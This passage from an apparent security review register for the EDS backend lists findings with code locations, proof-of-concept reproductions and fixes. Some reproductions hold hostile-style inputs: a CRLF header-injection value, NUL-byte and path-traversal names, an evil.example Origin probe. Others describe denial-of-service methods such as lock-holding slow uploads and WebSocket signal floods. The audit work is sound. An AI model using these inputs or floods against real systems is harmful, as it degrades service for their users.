- Reproduction: Would be confirmed by inserting an `eds_masterkey` row of version 3 in state NEXT and putting `AQAD...` into a Member's `salt`, then logging in. Also a restore of a database taken in the middle of a replacement into a stone which lacks the next source.
- To close it: Accept, or lock only after the same bad version is seen in rows of several tables; log once.

### R5-CRYPTO-9: The row seal's version field accepts leading zeros and five digits though versions are two bytes

- Severity: Info; SUSPECTED (read)
- Status: Open. round 5, crypto reviewer
- Scope: Backend
- Relevance: Fix if cheap: two spellings of one seal exist, nothing is gained by it; accept only the canonical decimal form up to 65535 (proposal of 2026-12-03; the owner may overrule)
- Where: RowSeal.java:268-286 (`versionOf`: "1.007.<mac>" reads as version 7, "1.99999.x" names version 99999)
- Reproduction: Read: the MAC does not cover the text of the version but selects the key, so a differently spelled version gives the same check; the job's `stale` test and the `LIKE` header tests use `versionOf` and treat both alike.
- To close it: Accept only the canonical decimal form up to 65535.

### R5-HTTP-2: Chat messages the feature allows (70000 bytes) cannot be sent over the WebSocket: the connection is closed with 1009 above about 64 KiB

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, http reviewer
- Scope: Backend
- Relevance: Fix if cheap: a pasted text can do it; a client which resends on reconnect may loop; one property and one test (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/.../socket/SocketEndpoint.java:36 (`MAX_FRAME_BYTES = 256 * 1024`, `setMaxTextMessageBufferSize`, `@OnMessage(maxMessageSize)`); eds-quarkus/src/main/webui/src/features/declarations/chat.json (`"size": 70000`), calendar `event` 32768 plus JSON escaping; no frame size in application.properties
- Reproduction: PoC http/ws3.mjs against a stone with `chat` on: ADD with 1000 and 60000 characters gives ADDED/DONE; with 66000: closed 1009 "Max frame length of 65536 has been exceeded". The REST route of the same entry (16 MiB) takes 70000.
- To close it: Set the frame limit of the WebSocket in the HTTP layer (`quarkus.websocket.max-frame-size` or the extension's equivalent) to at least MAX_FRAME_BYTES, or lower the declared sizes; add an integration test with a frame of 100 KiB.

### R5-HTTP-3 / R5-BBOX-1: A NUL character in the account name of a login, or in any id or name field which is not run through the name rule, is answered 594 or 500 on PostgreSQL

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, http and blackbox reviewers; H2 accepts the value (answer 404), so the H2-based tests can't see it
- Scope: Backend
- Relevance: Fix if cheap: one central check; a wrong answer class and log noise (an anonymous way to raise DATABASE_ERROR in the status counters), no data effect (proposal of 2026-12-03; the owner may overrule)
- Where: POST /members/login (`Authentication.accountName`, lookup by account name); /data/{copyData,moveData,updateData,deleteData} `dataId`, /data/fetchData `dataName`, /dataTypes/deleteDataType `typeName`, DELETE /data/{id}, DELETE /circles/{id}/features/{feature}, DELETE /dataTypes/{name}, DELETE /status/keys/{label}, POST /settings key: the values go straight into a query
- Reproduction: PoC http/ (POST /members/login {"accountName":"a\u0000b"}: 594 "The database could not answer the query", log `invalid byte sequence for encoding UTF8: 0x00`); PoC blackbox/fuzz2.py (4704 requests over all endpoints, 6 hits, all NUL on PostgreSQL: 500 "unexpected error" with a stack trace; `DELETE /data/%00`, `DELETE /status/keys/a%00b`: 500; `/dataTypes/%00`: 594).
- To close it: Reject control characters (U+0000 included) and non-UUID ids once, centrally in the request verification, for every String field; apply the name rule to the account name of every request and answer as an unknown account. The OpenAPI id `pattern` is not enforced (`GET /circles/not-a-uuid` answers 404, not 406). See R5-BBOX-8 for the entry name.

### R5-HTTP-4: No graceful stop: every request in flight is cut when the stone is told to stop

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, http reviewer
- Scope: Backend
- Relevance: Fix if cheap: restarts are rare and nothing is corrupted, but a long upload is lost and a request which committed and whose answer was cut is retried by the client (add data, add trustee); one property, and the container's stop timeout (Ops) must be longer (proposal of 2026-12-03; the owner may overrule)
- Where: eds-quarkus/src/main/resources/application.properties (no `quarkus.shutdown.timeout`); ShutdownEvent observers (RotationRunner, MasterKeyRotationRunner, PeerStartup) only stop their own work
- Reproduction: PoC http/ (SIGTERM during a 40 MB download with a WebSocket open): the stone was gone in 1.1 s, curl ended with `size_download=10550008 err=18`. A kill -9 in the middle of a first upload left a clean state (no content, re-upload works).
- To close it: `quarkus.shutdown.timeout` of 30 s or more (and `quarkus.shutdown.delay` if a proxy drains), so running requests finish and new ones get 503; the `podman stop` timeout of eds.sh and the stone script longer than that.

### R5-HTTP-6: The CORS preflight and `Access-Control-Allow-Headers` omit `If-Match`, which the upload endpoint declares

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, http reviewer
- Scope: Backend
- Relevance: Fix if cheap: one constant; cross-origin use is only the status screen today (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/.../services/OriginFilter.java:73 (`VALUE_HEADERS = "Content-Type, Authorization, Range, If-Range"`); DataService.uploadContent (`If-Match` parameter in openapi.json)
- Reproduction: PoC http/: OPTIONS /api/v1/data/x/content with `Access-Control-Request-Headers: if-match, authorization` and an allowed origin: 204 with Allow-Headers without If-Match.
- To close it: Add `If-Match` (and `If-None-Match`) to VALUE_HEADERS.

### R5-HTTP-7 / R5-FEAT-7 / R6-HTTP-13: Answers of the HTTP and REST layer which carry no EDS body or the wrong shape: 400, 404, 405, 414, 415 and 431 with an empty body, a malformed numeric query parameter answers a bare 404, and the HTML 404 of `/api/v1/%2e%2e/x` has no API headers

- Severity: Low; CONFIRMED; long-standing (BodyLimit and BodyReceiver answers by 47019591 and earlier)
- Status: Open. round 5, http and features reviewers. The 408/411 answers with returnCode 406 and the missing 408/411/413/503 in the contract are HTTP4-7 (parked); this row is the rest. R2-HTTP-5 is Partly because of the %2e%2e page
- Scope: Backend
- Relevance: Fix if cheap: document the three answer shapes in the contract or give every refusal an EDS body; a client can't tell a wrong parameter from a missing room; health checks on the API status code see nothing (documented: HTTP 200 for 503/594/401) (proposal of 2026-12-03; the owner may overrule)
- Where: BodyLimit.refuse (411 with `returnCode` 406), BodyReceiver (408 with 406), CommonService.runRequest (always HTTP 200), FailureMapper Javadoc ("every endpoint answers with the EDS answer"); CircleFeatureService.getEntries (`after`, `before`, `limit` as Long/Integer), getEntryCount (`after`), StatusService.getStatus (`since`)
- Reproduction: PoC http/ (chunked POST: 411 with returnCode 406; malformed JSON, `[1]`, a bad Base64 or enum: 400 with an empty body; unknown path 404, wrong method 405, media type 415, 414, 431: empty; `/api/v1/%2e%2e/x`: the HTTP layer's HTML page without the API headers). PoC features/ (`GET .../entries?limit=abc`, `?after=abc`, `.../count?after=abc`, `/status?since=abc`: 404 with an empty body).
- To close it: Take the four parameters as String and parse them in the manager (406), or add an exception mapper for the JAX-RS conversion failure; one failure handler which renders an EDS body for 400/404/405/414/415/431, and the API headers on every `/api` path before routing; document the three shapes.
- Re-found in round 6 (R6-HTTP-13): the same; add-on: the framework text of an HTTP-layer error tells the stack version

### R5-HTTP-8: `If-Match` is not read as a list and there is no 304 for `If-None-Match`

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, http reviewer
- Scope: Backend
- Relevance: Fix if cheap: a generic client library that sends a list gets a false 412 and may overwrite or give up; split on commas (proposal of 2026-12-03; the owner may overrule)
- Where: UploadDataManager.checkIfMatch (`ifMatch.trim()` compared whole); DataService.content (no conditional GET)
- Reproduction: PoC http/: `If-Match: "x", "<current etag>"` gives 412 (RFC 9110 allows a list); the exact quoted ETag and `*` work, `W/` is refused correctly; `GET .../content` with `If-None-Match: <etag>` is always 200.
- To close it: Split `If-Match` on commas before comparing; a 304 is optional.

### R5-HTTP-9: The default minimum pace of 32 KiB/s ends downloads and uploads of clients on slow links, and the message does not say which setting to change

- Severity: Low; SUSPECTED for real links (the cut itself CONFIRMED); caused by 974b6000, 3e24b752 (miss: the effect on slow links was an owner question, the missing hint in the message was not seen)
- Status: Open. round 5, http reviewer
- Scope: Backend
- Relevance: Owner decision: question: the default pace for downloads and uploads (the owner list already asks "settings or constants?"). Recommendation: name the setting in the 408 text and in the message of a cut upload now (cheap, no policy), keep 32 KiB/s until the topic 'Simple source-independent limits' decides the defaults (proposal of 2026-12-03; the owner may overrule)
- Where: Settings `eds.stream.min.bytes.per.second` (32768), `eds.stream.write.timeout.seconds` (60, also the grace), RateFloor, BodyReceiver (10 s grace for every JSON body)
- Reproduction: PoC http/: a 1 KiB/s reader is cut after about 50 s. A JSON body (login, addData with inline data up to 10 MiB) must keep 32 KiB/s after 10 s, so an inline upload of 10 MiB from a link under 256 kbit/s fails with 408.
- To close it: Name the setting in the 408 text and in the client-visible message of a cut upload; consider a default of 8 KiB/s.
- Owner decision: Default pace floor for slow links (R5-HTTP-9); recommendation: name the setting in the message now, decide the number with the limits topic.

### R5-HTTP-11 / R6-HTTP-6: The WebSocket accepts any `Origin`, has no limit of connections per Member after AUTH, and its read frames (GET, LIST, COUNT, JOIN) are not budgeted

- Severity: Low; SUSPECTED (read), the Origin acceptance CONFIRMED (`Origin: https://evil.example` gets 101)
- Status: Open. round 5, http reviewer
- Scope: Backend
- Relevance: Accept: needs a Member with a valid session (the AUTH frame is the only credential, so cross-site hijacking has nothing to ride on); a per-Member connection cap and a token bucket for read frames are hardening which could join the topic 'Simple source-independent limits'; compare R5-FEAT-6 (proposal of 2026-12-03; the owner may overrule)
- Where: SocketEndpoint (no origin check); SocketHub.spend (only ADD, CHANGE, REMOVE, CLOSE); SocketWorkProducer (frames run on the shared Quarkus worker pool); SessionConnection
- Reproduction: Would be confirmed by 100 connections of one session each sending LIST frames in a loop and measuring the latency of `/circles` (not run).
- To close it: A per-Member connection limit and a token bucket for read frames; check `Origin` against the CORS setting plus the stone's own host.
- Re-found in round 6 (R6-HTTP-6): the same: no cap per Member after AUTH, budgets per connection, reads unbudgeted (the signals are R5-FEAT-6)

### R5-DATA-2: `updateCircle`, `rotateCircle` and the other callers of `lockCircle` answer 500 for a Circle which is deleted while they wait

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, data reviewer. Same class as BLACKBOX4-4 (a stale row ends as 500)
- Scope: Backend
- Relevance: Fix if cheap: 500 and an error line in the log instead of "no such Circle" (404), nothing lost (proposal of 2026-12-03; the owner may overrule)
- Where: CommonDao.java:383-386 (`lockCircle`: `refresh(circle, PESSIMISTIC_WRITE)` throws EntityNotFoundException when the row is gone); callers ProcessCircleManager.java:248 (update), :322 (rotate), :275, ProcessTrusteeManager.java:149/334/400, ProcessMemberManager.java:260/767; `deleteCircle` uses `lockCircleIfThere` and answers 404
- Reproduction: PoC data/tD2.py: deleteCircle on one stone and updateCircle on the other at once, 24 rounds: 11 updates answered 500 "No row with the given identifier exists for entity CircleEntity".
- To close it: Catch EntityNotFoundException in `lockCircle` and throw the "no such Circle" EDSException, as `deleteCircle` does.

### R5-DATA-3 / R5-DATA-4 / R6-HTTP-2 / R6-HTTP-4 / R6-DATA-6: A slow upload to an object, and any number of requests which wait for its rows, can hold every database connection (logins and status answer 594/500 while it runs, up to an hour); large copies take two connections and no stream place

- Severity: Medium; CONFIRMED; long-standing (the upload's early lock is part of the lock-order work of d106c886 and later, the missing timeout is old)
- Status: Open. round 5, data reviewer. R2-HTTP-1 (the upload holding a connection while its body arrives) is Partly because of it
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of service by one Member or by accident with a few clients (a slow phone upload of a replaced file while another client copies or moves the object), no data loss; a lock timeout alone closes the first class; joins the topic 'Simple source-independent limits' (proposal of 2026-12-03; the owner may overrule)
- Where: DataDao.java:157-180 (`lockContentWithThumbnails`, FOR UPDATE without timeout), :143 (`lockData`), CommonDao.java:248 (`lockMetadata`); UploadDataManager.java:134-140 (locks taken before the body is read); no `lock_timeout` anywhere; pool of 30 (`EDS_DB_POOL_SIZE`), acquisition 5 s; ProcessDataManager.java:314-376 (copy and move take no place of StreamLimit); ContentCopier.java (Reader.start opens a second connection); StandardSetting STREAM_MAX_DOWNLOADS (16) covers downloads and uploads only
- Reproduction: PoC data/tL.py: one upload at 40 KB/s to object X plus 34 copyData of X by the same Member: 27 sessions waiting for a lock, 41 connections; a login answered 594 after 5.0 s three times, GET /status 500, 7 copies 500, the rest finished after the upload ended. PoC data/tP.py: 40 parallel copies of an 11 MiB object: 27 x 200, 12 x 500, 1 x 594 ("Unable to acquire JDBC Connection"), a probe of /status took 4.6 s. Data stayed consistent.
- To close it: A lock timeout for the transactions of the requests (`SET LOCAL lock_timeout = '10s'` or `options=-c lock_timeout=10000` in the JDBC URL; 55P03 answered 503 by ConflictFailures); a stream place (`StreamLimit.SHARED.take`) before the transaction of a streamed copy or move; "acquisition timeout" mapped to SERVICE_BUSY.
- Re-found in round 6 (R6-HTTP-2): copy and move take two connections and no `StreamLimit` place (`ContentCopier.copyStreamed`; `ShareBean.processData`; `UploadDataManager :133` is the only taker besides downloads); the row has the PoC and the fix (a place before the transaction)
- Re-found in round 6 (R6-HTTP-4): a starved pool answers 500, not 503 (`ConflictFailures` STATES / TYPES have no acquisition timeout); the row's fix names the mapping; add the log noise of one stack trace per request
- Re-found in round 6 (R6-DATA-6): the pool budget: the fixed connections (peer listener and sender, up to 4 claims) are not in the default arithmetic of 30 minus 16 (application.properties :42-45); copies take two connections; whether the rotation workers take two each and no place: not checked (RotationBean)

### R5-DATA-5: `updateData` writes content to a folder or to the root folder of a Circle; the content endpoints refuse it ("Folders have no content")

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, data reviewer. Related to TOPIC1-1 (the contract of updateData)
- Scope: Backend
- Relevance: Fix if cheap: unreadable content which costs storage (on the root it stays until the Circle is deleted); one check (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessDataManager.java:143-196 (`processUpdateData`: no folder check before `checkData`, `refuseRoot` only when a name is given); UploadDataManager.java:~103 and MediaManager.findDataObject refuse folders
- Reproduction: PoC data/: `PUT /data/{folder}/content` answers 405; `POST /data/updateData` with the folder's `dataId` and `data` answers 200 and stores an `eds_data` row (`select count(*) from eds_data where metadata_id=<folder>` gives 1); the root folder the same (69 bytes counted in `eds_circle_storage`).
- To close it: In `processUpdateData` refuse `data` for a folder (as the upload does) and call `refuseRoot` for any data.

### R5-DATA-6: A copy and a delete of the Circle can deadlock: the copy creates its target row before it takes the source content row, against the order the delete (and the comments) rely on

- Severity: Low; CONFIRMED; long-standing (the lock-order commits d106c886 and later fixed the other writes, not this one)
- Status: Open. round 5, data reviewer. See also the owner question "Delete of a Circle while writes are in flight" (Owner decisions waiting)
- Scope: Backend
- Relevance: Fix if cheap: 503 and a retry (twice the Stone Administrator's `deleteCircle` lost), nothing damaged; swap two calls (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessDataManager.java:314-331 (`createMetadata` inserts the target row, a key share on the folder and Circle rows, then `dao.lockData(sourceId)` takes the content row FOR UPDATE); CommonDao.java:528-545 (`lockRowsOfCircle`, whose Javadoc says the delete and the writes "never wait for each other")
- Reproduction: PoC data/tB.py (8 writers incl. copies, delete after 1.5 s, 4 rounds): the PostgreSQL log shows `deadlock detected` between `SELECT key_id FROM eds_data WHERE id = $1 FOR UPDATE` (copy) and `SELECT id FROM eds_metadata WHERE circle_id = $1 ORDER BY id FOR UPDATE` (delete); mostly the copies lose, twice `deleteCircle` answered 503.
- To close it: In `copyDataToTargetCircle` lock the source content row (`findContentInfo`, `lockData`) before `createMetadata`; or let the Circle delete take the metadata rows first; then the comments are true.

### R5-DATA-7 / R6-DATA-1: The sanity check reads a checksum and then the parts in separate READ COMMITTED statements: a write which commits in between marks sound content FAILED for good

- Severity: Low; SUSPECTED (the window is shorter than the check of 200 MiB; confirm with an object of some GiB or a test which commits a replacement between `findChecksum` and `digest`)
- Status: Open. round 5, data reviewer
- Scope: Backend
- Relevance: Fix if cheap: a false "damaged" mark, an alarm, and the rotation of that Circle can't end (`findDataOnKey` skips FAILED rows); the check looks at an object once per 180 days, so rare (proposal of 2026-12-03; the owner may overrule)
- Where: SanityManager.java:140-160 (`processEntity`: `data.findChecksum`, then `digest` with one query per part), SanitizerBean.java:96-108 (`StreamTransaction.run`, no isolation); contrast ContentStreamer.java:261 and ContentCopier.java:232 (REPEATABLE READ); RotationDao.java:122
- Reproduction: Read only (reproduction tried, no hit): a replacement between the read of `checksum` and the reads of the parts gives another digest, FAILED is stored, `findNextBatch` takes OK rows only.
- To close it: Run the reads in `REPEATABLE READ READ ONLY` (as the download does) and write the status in a short second statement; or read the checksum after the digest and compare the two reads.
- Re-found in round 6 (R6-DATA-1): the same flaw; facets the row lacks (data reviewer, Medium; the row keeps Low: it needs the sanity job and a rewrite of the same object together): (a) the FAILED write is by id, not `where checksum = ?` (`DataDao :123`, `DataEntity :55`), so it can also overwrite an OK which a later upload set; (b) `ShareBean.streamContent :283-290` has the same shape: a damage seen in the REPEATABLE READ snapshot of the stream is written FAILED by data id in a later transaction, also onto content replaced in between; (c) a large object has no healing path (an inline fetch resets FAILED to OK, `FetchDataManager :218-237`; a successful stream or sanity pass does not), only replacing or deleting it clears the status; (d) a rotation rewrites in place with the same length (`ContentCopier.Target.rotation`), so the mixed read passes the length check and only the checksum differs; the sanity job and the rotation run together (the claims `SANITY` and `ROTATION` do not exclude each other); consequence: `RotationDao.findDataOnKey` skips FAILED while `RotationManager.end :275` counts all rows on the retiring key, so the rotation can never end ("can't end yet", hourly, for good). The reviewer's fix: check in one snapshot (`REPEATABLE READ READ ONLY`), write the status in a second transaction `where id = :id and checksum = :checksum`, let a full successful stream or sanity pass reset FAILED to OK, and let the rotation try FAILED objects once more

### R5-DATA-8: A restore after a MasterKey replacement needs the old secret, which the guide does not tell to keep

- Severity: Info; SUSPECTED (read from RUNNING.md and the key-check behaviour seen)
- Status: Open. round 5, data reviewer
- Scope: Docs
- Relevance: Fix if cheap: one sentence in Backup; an operator who destroys the old secret makes the older dumps unreadable (proposal of 2026-12-03; the owner may overrule)
- Where: RUNNING.md:1319 and 1324-1352 ("the new secret is the one to keep"; "the same MasterKey as the stone which the backup was made of")
- Reproduction: Read: a dump from before the flip holds version 1 as the active MasterKey; it opens only with the old secret as `EDS_MASTERKEY_URL` (and the new as next); a stone with the wrong current source stays locked ("doesn't match the stored key check value").
- To close it: Add to Backup: keep each replaced secret as long as a dump made under it is kept.

### R5-FEAT-1 / R6-CRYPTO-1 / R6-DATA-2: The hourly and start-up sweep of expired Sessions and Invitations is wrong in any JVM time zone east of UTC (the shipped container is Europe/Berlin)

- Severity: Medium; CONFIRMED (PoC; the two queries also read here); long-standing
- Status: Open. round 5, features reviewer
- Scope: Backend
- Relevance: Fix if cheap: users are logged out 1 to 2 hours early (a default session of 8 hours loses its last hours; a timeout under 2 hours means until the next sweep) and invitations vanish early; no data loss and no widening of access (authentication compares in UTC); a small fix; not Blocks, but it happens in the shipped container (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/.../model/entities/SessionEntity.java:52 (`session.removeExpired`: `where s.expire <= current_timestamp`), MemberEntity.java:66 (`member.removeExpiredInvitations`: `invitationExpire <= current_timestamp`); SanityManager.clearExpired (SanitizerBean.sanitize at start-up and hourly); `ENV TZ=Europe/Berlin` in accessories/podman/Containerfile:34 and `-e TZ=Europe/Berlin` in eds.sh:859
- Reproduction: PoC features/ctl.py on PostgreSQL: with `eds.session.timeout.minutes=60` and `eds.invitation.timeout.hours=1`, three sessions and one invitation made at 14:07 UTC; restart with `-Duser.timezone=Europe/Berlin`: the start-up sweep deleted all of them 59 minutes early ("No Session could be found."); the control run with `-Duser.timezone=UTC` kept everything.
- To close it: Compare against a parameter made in Java, `Utilities.newDate()`, as every other time check does (`where s.expire <= :now`); add a test which runs the sweep under a non-UTC `user.timezone`; optionally `-Duser.timezone=UTC` in the container.
- Re-found in round 6 (R6-CRYPTO-1): the same flaw (`SessionEntity :50-52`, `MemberEntity :64-66`); the effect is early logout and lost invitations, not access; the reviewer rated it Medium, the same as the row
- Re-found in round 6 (R6-DATA-2): exactly the same two queries and the same container time zone; nothing new

### R5-FEAT-2 / R6-FEAT-9: A feature in a Circle with a few thousand entries cannot be removed, and a rule change on a large history blocks the feature and the Circle

- Severity: Medium (High for a long-lived chat room); CONFIRMED; long-standing
- Status: Open. round 5, features reviewer
- Scope: Backend
- Relevance: Fix if cheap: the largest fix of this round (bounded batches, set-based deletes); a family chat reaches 3000 messages in a year or two, and a changed `keep` rule on an old room is a plausible edit; nothing is lost, the room is unusable until the declaration is put back (proposal of 2026-12-03; the owner may overrule)
- Where: FeatureManager.removeCircleFeature (345-372), prune (898-910, called from addEntry :443 and entries :626-630), remove (882-895); transaction timeout of 60 s
- Reproduction: PoC features/t15.py 3000 (PostgreSQL): 1000 entries are removed in 8.6 s, 3000 fail after 60 s (503, rolled back, the Circle lock held for those 60 s); features/t16.py: 3000 chat messages, declaration replaced with `keep: count:100`: every add answers 503 and blocks the Circle for 60 s; with `age:S` (H2, 6000 expired entries, t14.py) every listing answers 503 for ever.
- To close it: Delete entries and their content with set-based statements (children first), or in bounded batches (prune at most N per request; remove a feature in batches with a commit between); refuse a declaration change whose prune is large, or prune in the background.
- Re-found in round 6 (R6-FEAT-9): the same loop (`removeCircleFeature :345-372` per entry under the lock)
- Also (R6-FEAT-9b, Info, a two-administrator accident, no row of its own): `deleteFeature :259-271` counts without the lock and `dao.delete` has no `flushChecked`, so a concurrent first use of the feature in a Circle ends in a foreign key violation answered 503 or unexpected instead of ILLEGAL_ACTION; fix: `flushChecked` with the refusal, as `createFolder :929`

### R5-FEAT-3 / R6-AUTHZ-12 / R6-DATA-3 / R6-FEAT-1: Reading a feature with expired entries deletes them without the Circle lock: concurrent readers get 503, and `count` and `entry` still count expired entries

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, features reviewer. Same code as R5-FEAT-2
- Scope: Backend
- Relevance: Fix if cheap: sporadic failed reads (location tracks after a quiet day, several clients open at once); a cursor with `after` plus `count` disagrees with the list (proposal of 2026-12-03; the owner may overrule)
- Where: FeatureManager.entries (613-641: a read request which runs `prune` without taking the Circle lock), `count` (654) and `entry` (591) don't prune
- Reproduction: PoC features/t4.py: 40 expired notes, 8 parallel listings: one 200, seven 503 "conflicted"; features/t5.py: after 2.2 s `count` said 5 while the list said 0.
- To close it: Prune in a write path under the lock (or by a periodic job), and let `count` and `entry` use the same age filter (`added >= cutoff`).
- Re-found in round 6 (R6-AUTHZ-12): the same flaw (`FeatureManager :628` prunes on the read path without the Circle lock)
- Re-found in round 6 (R6-DATA-3): the same flaw, nothing new
- Re-found in round 6 (R6-FEAT-1): the same code and fix; the answer to a concurrent reader is 503 busy (the PoC above), not 500 as the report guesses; the slow first list after a backlog is R5-FEAT-2

### R5-FEAT-4 / R6-FEAT-2: A removed or deleted Member's entries stay for good, among them the last position and tracks, and nobody can remove them

- Severity: Medium (location), Low (chat); CONFIRMED; long-standing (design of the rules)
- Status: Open. round 5, features reviewer. The declarations are files of the Rune sources which the stone loads: second scope Rune
- Scope: Backend
- Relevance: Owner decision: question: may Circle Administrators remove entries of a departed Member, and are that Member's `keep member` entries removed when they leave or the account is deleted? A rule change, no schema change. Recommendation: yes, add `administrators` to the remove rule of `position`, `track` and `message`, and remove a leaving Member's `position` and `track` (proposal of 2026-12-03; the owner may overrule)
- Where: location.json (`position`: keep member, remove author; `track`: remove author, keep age:86400), chat.json (`message`, `reaction`: remove author only), FeatureManager.allowed (789-802: the author "is one only while it may still add entries")
- Reproduction: PoC features/t7.py: carol shared a position, was removed from the Circle, then her account was deleted: the room still lists her `position` entry with her member id (account name null) and its coordinates; neither she nor an administrator can remove it. A Member lowered to READ can't remove their own old chat messages either.
- To close it: Add `administrators` to the remove rule of `position`, `track` and `message`; remove (or let administrators remove) the `keep member` entries when a Trustee is removed or an account is deleted (the owner tag), or let the removal of a Trustee offer "also remove their entries".
- Owner decision: Removal of a departed Member's entries and the remove rule (R5-FEAT-4); recommendation: yes.
- Re-found in round 6 (R6-FEAT-2): the same; a re-invited Member regains the rights over their old entries because the owner tag is derived from the Member id (reviewer: Medium for the location pin of an ex-Member, Low for chat)

### R5-FEAT-5 / R6-FEAT-4: Declaration checks are too loose: a huge `age` makes every add and listing answer 500, kinds which can never get a first entry, deep nesting answers 500, a dropped kind strands its entries

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, features reviewer
- Scope: Backend
- Relevance: Fix if cheap: needs the Stone Administrator (a typo); availability of one feature until the declaration is corrected (proposal of 2026-12-03; the owner may overrule)
- Where: FeatureDeclaration.keep (343-374), checkAbout (293-302), readObject (257-270); FeatureManager.prune (901: `Utilities.newDate().minusSeconds(...)` throws)
- Reproduction: PoC features/ (a) `"keep":"age:9223372036854775807"` accepted; add and list then answer 500 in every Circle; (b) a kind `about` itself or two kinds about each other accepted, no first entry possible; (c) 8000 nested arrays: 500, not 406; (d) a replaced declaration which drops a kind strands its entries (t6.py); (e) the version can go back to a lower number.
- To close it: Bound `age` (for example 10 years) and `count`, reject `about` cycles and a kind about itself, catch the parser's RuntimeException as 406, refuse (or warn about) a replacement which drops a kind that entries use.
- Re-found in round 6 (R6-FEAT-4): a replaced declaration is retroactive: points (d) and (e) of the row; a tightened keep purges (R5-FEAT-2); `kind` throws for an unknown kind in change / remove / close (`FeatureManager :734-740`)

### R5-FEAT-6 / R6-FEAT-6: Signal frames have no frame-rate limit: an empty signal is free, and each signal is authenticated against the database before the interval is looked at

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, features reviewer
- Scope: Backend
- Relevance: Accept: needs a hostile Member who has joined a Circle; a cheap fix if wanted (spend one unit of a frame budget before the database check, a signal costs at least 1); joins R5-HTTP-11 (proposal of 2026-12-03; the owner may overrule)
- Where: SocketHub.signal (~1087-1105) and Budget (`signals.take(signal.length())`, take(0) always passes); features.signal -> FeatureManager.signal (verifyRequest and a Trustee read for every frame)
- Reproduction: PoC features/ws/Ws.java flood: 3000 empty SIGNAL frames to `calls` in 0.13 s were all handled and delivered (roughly 600 to 1000 a second for one connection, each with a database read).
- To close it: Spend one unit of a frame budget (like ENTRY_BURST) before the database check, and let a signal cost at least 1 even when empty.
- Re-found in round 6 (R6-FEAT-6): the same, three parts: no per-Member or per-period limit on REST writes, free empty signals, and the budget; see also R5-HTTP-11 and RUNE4-7 (Accepted)

### R5-FEAT-8: Data Type values are not checked as media types

- Severity: Info; CONFIRMED; long-standing
- Status: Open. round 5, features reviewer
- Scope: Backend
- Relevance: Fix if cheap: none today (downloads always send `application/octet-stream` with `attachment`, `nosniff` and a sandbox CSP), defence in depth; only the Stone Administrator writes them (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessDataTypeManager.doProcess (`type = request.getType().trim()`), ProcessDataTypeRequest validation (only empty or over 255 characters is refused)
- Reproduction: PoC features/: `PUT /dataTypes/{name}` with `text/plain\r\nX-Evil: 1`, `not a type` and `text/\x00html` are stored.
- To close it: Check `type/subtype` token characters at the boundary.

### R5-BBOX-8: Entry name: a NUL at either end is dropped silently instead of refused

- Severity: Info; CONFIRMED; caused by the feature code (reviewer; miss of the features work: the rule of c03b7113 runs after `String.trim()`, which removes control characters at both ends)
- Status: Open. round 5, blackbox reviewer
- Scope: Backend
- Relevance: Fix if cheap: the stored name differs from the one sent and two names which differ only by a NUL collide; use the check the other names use (proposal of 2026-12-03; the owner may overrule)
- Where: POST /circles/{id}/features/{f}/entries field `name`; FeatureManager.java:825-830 (`name.trim()` then `NameRule.flaw(trimmed, false)`)
- Reproduction: PoC blackbox/: name `../../x\u0000` was accepted and stored as `../../x`; the other names (Circle, data, Member, display) are refused with 406 for an invisible character. Names with `../` are accepted, harmless (never a path).
- To close it: Run the rule before the trim, or take the normalisation the other names use (`normalisedName`); see R5-HTTP-3 for a central check.

### R5-BBOX-10: The log lines of a lost name race carry names and the full SQL

- Severity: Info; CONFIRMED; long-standing
- Status: Open. round 5, blackbox reviewer
- Scope: Backend
- Relevance: Fix if cheap: one logging line; log volume and names going to wherever the logs go, nothing the database does not show (proposal of 2026-12-03; the owner may overrule)
- Where: Hibernate logger `org.hibernate.orm.jdbc.error` at WARN for expected unique violations (12 parallel addData with one name, 8 parallel createCircle): per conflict two lines with the insert statement and its values; on PostgreSQL the DETAIL `Key (...)=(...)` too
- Reproduction: PoC blackbox/ stone.log of the H2 run.
- To close it: `quarkus.log.category."org.hibernate.orm.jdbc.error".level=ERROR` (or filter SQLState 23505), as the conflicts are answered correctly.

### R5-BBOX-11: PostgreSQL connection security is not covered by the documentation or the example URLs

- Severity: Low; SUSPECTED
- Status: Open. round 5, blackbox reviewer. The deployment shape is undecided (the database is usually on the same host)
- Scope: Docs
- Relevance: Fix if cheap: one paragraph and an example; pgjdbc defaults to opportunistic TLS without a certificate check, so a database on another host shows names, keyed session hashes and the pool password to a network observer (proposal of 2026-12-03; the owner may overrule)
- Where: RUNNING.md:70 (`EDS_DB_URL=jdbc:postgresql://dbserver:5432/eds`, a remote host); `stone` (host.containers.internal); no mention of `sslmode`, a certificate or the database role's rights
- Reproduction: Read only.
- To close it: A paragraph and an example with `?sslmode=verify-full&sslrootcert=...` in RUNNING.md and `stone help`.

### R5-BBOX-13: The scripts eds.sh and `stone` build JSON by string concatenation: an account name with a quote or backslash breaks the request

- Severity: Info; SUSPECTED (not run)
- Status: Open. round 5, blackbox reviewer
- Scope: Ops
- Relevance: Accept: the operator's own input; tooling only (proposal of 2026-12-03; the owner may overrule)
- Where: eds.sh ~1260 (`printf '{"accountName":"%s",...}' "${adminAccount}"`), `stone` (the same style for masterkey load); the claim code is checked for a quote or backslash, the account name apparently not
- Reproduction: Read only.
- To close it: Check the name against the name rule or build the JSON with jq or python.

### DOC5-1: The comments of eds-schema.sql disagree with the schema: "No BOOLEAN" while eds_members has two BOOLEAN columns, outdated comments above eds_members, and ticket ids

- Severity: Info; CONFIRMED (read)
- Status: Open. found by the rewrite of the documents on 2026-12-03
- Scope: Backend
- Relevance: Fix if cheap: comments only (proposal of 2026-12-03; the owner may overrule)
